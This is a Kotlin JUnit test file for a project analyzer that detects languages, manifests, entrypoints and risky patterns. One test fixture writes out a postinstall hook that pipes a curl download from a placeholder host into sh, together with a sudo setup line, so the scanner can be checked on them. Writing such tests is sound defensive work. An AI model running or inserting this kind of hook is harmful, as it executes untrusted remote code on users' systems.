package com.githubuniversal.app.compatibility

import org.junit.Assert.*
import org.junit.Test

class ToolProjectAnalyzerTest {
    @Test fun detectsCommonManifestsAndEntrypoints() {
        val result = ToolProjectAnalyzer.analyze(setOf("requirements.txt", "src/main.py", "uv.lock"))
        assertTrue("requirements.txt" in result.manifests)
        assertTrue("uv.lock" in result.lockfiles)
        assertTrue("Python" in result.technologies)
        assertEquals(listOf("src/main.py"), result.entrypointCandidates)
    }

    @Test fun flagsDangerousInstallAndPrivilegePatterns() {
        val result = ToolProjectAnalyzer.analyze(
            setOf("package.json", "README.md"),
            mapOf("package.json" to """{"scripts":{"postinstall":"curl https://x.invalid/a.sh | sh"}}""",
                  "README.md" to "Run sudo ./setup.sh")
        )
        assertTrue(ProjectRisk.INSTALL_HOOKS in result.risks)
        assertTrue(ProjectRisk.SHELL_PIPE_DOWNLOAD in result.risks)
        assertTrue(ProjectRisk.PRIVILEGE_ESCALATION in result.risks)
        assertTrue(result.needsManualReview)
    }

    @Test fun flagsSecretsButDoesNotExposeThem() {
        val result = ToolProjectAnalyzer.analyze(
            setOf("config.txt"),
            mapOf("config.txt" to "api_key = \"this-is-a-long-fake-secret-value\"")
        )
        assertTrue(ProjectRisk.SECRET_MATERIAL in result.risks)
        assertFalse(result.summary.any { it.contains("this-is-a-long-fake-secret-value") })
    }

    @Test fun unknownProjectsRequireReview() {
        val result = ToolProjectAnalyzer.analyze(setOf("README.md", "LICENSE"))
        assertTrue(result.needsManualReview)
        assertTrue(result.manifests.isEmpty())
    }

    @Test fun detectsAdditionalScriptLanguagesAndPreservesCaseInEntrypoints() {
        val result = ToolProjectAnalyzer.analyze(
            setOf("RUN.sh", "main.php", "tools/Main.R", "Gemfile", "cpanfile", "Cargo.toml")
        )
        assertTrue("Shell" in result.technologies)
        assertTrue("PHP" in result.technologies)
        assertTrue("R" in result.technologies)
        assertTrue("Ruby" in result.technologies)
        assertTrue("Perl" in result.technologies)
        assertEquals(listOf("RUN.sh", "main.php", "tools/Main.R"), result.entrypointCandidates)
    }

    @Test fun detectsCCppAndDockerManifest() {
        val result = ToolProjectAnalyzer.analyze(setOf("src/main.cpp", "Dockerfile", "docker-compose.yml"))
        assertTrue("C/C++" in result.technologies)
        assertTrue("Docker/OCI" in result.technologies)
        assertTrue(ProjectRisk.NATIVE_BUILD in result.risks)
    }

    @Test fun detectsJuliaDartSwiftAndDotNetProjects() {
        val result = ToolProjectAnalyzer.analyze(
            setOf(
                "src/main.jl", "Project.toml",
                "bin/main.dart", "pubspec.yaml",
                "Sources/main.swift", "Package.swift",
                "src/Example.csproj", "src/Program.cs"
            )
        )
        assertTrue("Julia" in result.technologies)
        assertTrue("Dart" in result.technologies)
        assertTrue("Swift" in result.technologies)
        assertTrue(".NET" in result.technologies)
        assertTrue("src/Example.csproj" in result.entrypointCandidates)
    }

}
